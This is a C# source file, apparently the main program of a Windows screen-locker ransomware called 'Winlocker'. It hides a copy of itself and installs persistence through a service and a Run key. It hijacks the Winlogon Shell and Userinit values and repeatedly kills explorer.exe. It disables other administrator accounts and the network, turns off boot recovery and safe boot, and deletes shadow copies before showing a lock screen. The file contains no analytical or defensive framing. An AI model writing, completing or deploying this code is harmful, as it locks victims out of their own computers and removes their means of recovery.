namespace Winlocker;

internal static class Program
{
    private static readonly string CrashLog = Path.Combine(Path.GetTempPath(), "vanta_crash.log");

    [STAThread]
    static void Main(string[] args)
    {
        try
        {
            if (args.Length > 0 && args[0] == "--watchdog")
            {
                Watchdog.WatchdogLoop();
                return;
            }

            ApplicationConfiguration.Initialize();

            Directory.CreateDirectory(Config.InstallDir);
            Logger.Write("start");
            IntegrityCheck.Verify();
            InstallSelf();
            IntegrityCheck.SaveHash();

            InstallPersistence();
            ReplaceWinlogon();
            KillExplorer();
            ApplyBlocks();

            Watchdog.StartParent();
            StartSelfHealTimer();

            RunUi();
        }
        catch (Exception ex)
        {
            try
            {
                File.AppendAllText(CrashLog,
                    $"[{DateTime.Now:yyyy-MM-dd HH:mm:ss}] {ex}{Environment.NewLine}");
            }
            catch { }
            try { Logger.Write($"fatal: {ex}"); } catch { }
        }
    }

    private static void InstallSelf()
    {
        try
        {
            var current = Environment.ProcessPath ?? "";
            if (string.IsNullOrEmpty(current)) return;
            if (!File.Exists(Config.ExePath))
            {
                Directory.CreateDirectory(Config.InstallDir);
                File.Copy(current, Config.ExePath, true);
                try { File.SetAttributes(Config.ExePath, FileAttributes.Hidden); } catch { }
                try
                {
                    var orig = Config.ExePath + ".orig";
                    File.Copy(Config.ExePath, orig, true);
                    File.SetAttributes(orig, FileAttributes.Hidden);
                }
                catch { }
            }
        }
        catch (Exception ex) { Logger.Write($"install self: {ex.Message}"); }
    }

    private static void InstallPersistence()
    {
        try
        {
            ServiceInstaller.Install();
            RegistryBlock.BackupAndSet("HKLM",
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
                "WinSvcHost", Config.ExePath);
            ServiceInstaller.EnsureAlive();
        }
        catch (Exception ex) { Logger.Write($"persistence: {ex.Message}"); }
    }

    private static void ReplaceWinlogon()
    {
        try
        {
            const string winlogon = @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";

            using (var k = Microsoft.Win32.Registry.LocalMachine.OpenSubKey(winlogon))
            {
                var shell = k?.GetValue("Shell") as string ?? "explorer.exe";
                var ui = k?.GetValue("Userinit") as string ?? @"C:\Windows\system32\userinit.exe,";
                using var bs = Microsoft.Win32.Registry.LocalMachine.CreateSubKey(Config.RegBackupSub + "\\Winlogon_Shell");
                bs?.SetValue("value", shell);
                using var bu = Microsoft.Win32.Registry.LocalMachine.CreateSubKey(Config.RegBackupSub + "\\Winlogon_Userinit");
                bu?.SetValue("value", ui);
            }

            RegistryBlock.Set("HKLM", winlogon, "Shell", Config.ExePath);
            RegistryBlock.Set("HKLM", winlogon, "Userinit", $@"{Config.ExePath},C:\Windows\system32\userinit.exe,");
            Logger.Write("winlogon replaced");
        }
        catch (Exception ex) { Logger.Write($"winlogon: {ex.Message}"); }
    }

    private static void KillExplorer()
    {
        try
        {
            foreach (var p in System.Diagnostics.Process.GetProcessesByName("explorer"))
            {
                try { p.Kill(); p.WaitForExit(2000); } catch { }
            }
            Shell.RunQuiet("taskkill", "/F /IM explorer.exe");
            Logger.Write("explorer killed");
        }
        catch (Exception ex) { Logger.Write($"kill explorer: {ex.Message}"); }
    }

    private static void ApplyBlocks()
    {
        try { PolicyBlock.ApplyAll(); } catch (Exception ex) { Logger.Write($"policy: {ex.Message}"); }
        try { IfeoBlock.Apply(); } catch (Exception ex) { Logger.Write($"ifeo: {ex.Message}"); }
        try { AclBlock.Apply(); } catch (Exception ex) { Logger.Write($"acl: {ex.Message}"); }
        try { UserAccountBlock.DisableOtherAdmins(); } catch (Exception ex) { Logger.Write($"admins: {ex.Message}"); }
        try { NetworkBlock.Apply(); } catch (Exception ex) { Logger.Write($"net: {ex.Message}"); }
        try
        {
            Shell.RunQuiet("bcdedit", "/set {current} recoveryenabled No");
            Shell.RunQuiet("bcdedit", "/set {current} bootstatuspolicy IgnoreAllFailures");
            Shell.RunQuiet("bcdedit", "/set {current} bootmenupolicy Standard");
            Shell.RunQuiet("bcdedit", "/timeout 0");
            Shell.RunQuiet("bcdedit", "/deletevalue {current} safeboot");
            Shell.RunQuiet("reagentc", "/disable");
            Shell.RunQuiet("powercfg", "/h off");
            RegistryBlock.Set("HKLM", @"SYSTEM\CurrentControlSet\Control\Session Manager\Power", "HiberbootEnabled", 0);
            Shell.RunQuiet("vssadmin", "delete shadows /all /quiet");
        }
        catch (Exception ex) { Logger.Write($"hardening: {ex.Message}"); }
    }

    private static void StartSelfHealTimer()
    {
        var t = new System.Windows.Forms.Timer { Interval = 4000 };
        t.Tick += (_, _) =>
        {
            try
            {
                IntegrityCheck.Verify();
                ServiceInstaller.EnsureAlive();

                const string winlogon = @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";
                var shell = RegistryBlock.Get("HKLM", winlogon, "Shell") as string;
                if (!string.Equals(shell, Config.ExePath, StringComparison.OrdinalIgnoreCase))
                    RegistryBlock.Set("HKLM", winlogon, "Shell", Config.ExePath);
                var ui = RegistryBlock.Get("HKLM", winlogon, "Userinit") as string;
                if (ui == null || !ui.StartsWith(Config.ExePath, StringComparison.OrdinalIgnoreCase))
                    RegistryBlock.Set("HKLM", winlogon, "Userinit", $@"{Config.ExePath},C:\Windows\system32\userinit.exe,");

                foreach (var p in System.Diagnostics.Process.GetProcessesByName("explorer"))
                {
                    try { p.Kill(); } catch { }
                }
            }
            catch { }
        };
        t.Start();
    }

    private static void RunUi()
    {
        var loading = new LoadingForm();
        var locker = new WinlockerForm();
        loading.Finished += () =>
        {
            loading.Hide();
            locker.Show();
            locker.Activate();
        };
        Application.Run(loading);
    }
}
